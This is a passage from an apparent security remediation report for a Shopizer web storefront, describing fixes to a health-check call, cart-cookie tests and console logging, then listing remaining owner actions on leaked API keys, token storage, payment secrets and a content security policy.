- **F-9, health ping:** the app made one deliberate absolute-URL call, `WebService.get(APP_BASE_URL + '/actuator/health/ping')` in `Header.js`. With `allowAbsoluteUrls: false` it became `.../api/v1/http://.../actuator/health/ping`, the health check failed and every page redirected to `/not-found`. It now uses `WebService.getRoot('/actuator/health/ping')` on a second, token-less axios instance whose `baseURL` is `APP_BASE_URL`. As a side effect the (public) health ping no longer carries the bearer token.
- **F-6, existing test:** `cartReducer.test.js` had a test that pinned the old behaviour ("removes the cookie-named localStorage key, not GET_SHOPIZER_CART_ID (current behaviour)"). It asserted the SR-09 bug, so it was replaced by tests that assert the fixed behaviour (cookie deleted from a deeper route, `GET_SHOPIZER_CART_ID` cleared).
- **F-7:** besides the esbuild `pure` setting, one `onChange={(a) => console.log(...)}` in `Checkout.js` (its result is used, so `pure` cannot remove it) was replaced by a no-op handler. The production bundle now contains no `console.log`; `scripts/smoke-test.sh --prod` fails if the `cookie !!!` or `Cart parameters` strings come back.
- **F-8:** the root `env-config.js` is tracked in git; it was regenerated rather than untracked.

## 7. Remaining actions for the owner

1. **Google API keys in history (SR-06):** revoke the four keys listed in SR-06, or confirm in the Google Cloud console that they are restricted by HTTP referrer and by API. History was not rewritten. Supply any new key only through `APP_MAP_API_KEY` and restrict it by referrer.
2. **Token handling (SR-02, SR-08):** move the bearer token to an httpOnly, Secure, SameSite session cookie issued by the Shopizer backend (with CSRF protection), add server-side logout/revocation and short JWT expiry. Decide on an idle-logout policy and add a 401 handler that clears the session.
3. **Nuvei (SR-05):** build the server-side order/hash endpoint before offering `APP_PAYMENT_TYPE=NUVEI`; until then treat it as unsupported. If a Nuvei secret was ever set in a deployment of the old image, rotate it (it was published in `env-config.js`).
4. **Full CSP (SR-04):** design and test an enforced `script-src`/`connect-src`/`frame-src`/`img-src` policy rendered at container start from `APP_BASE_URL`, with a Stripe and Google Maps test pass. The baseline in `conf/snippets/security-headers.conf` only covers `object-src`, `base-uri` and `frame-ancestors`. Do not use `Content-Security-Policy-Report-Only` with the current smoke test, because violations are console messages.
5. **Deployment:** the nginx header check was run with the host nginx 1.18 against a production build. Docker is not available here, so the image build itself was not run. Existing carts keep working (cookie name unchanged; the cookie is re-written with the new flags on the next start).
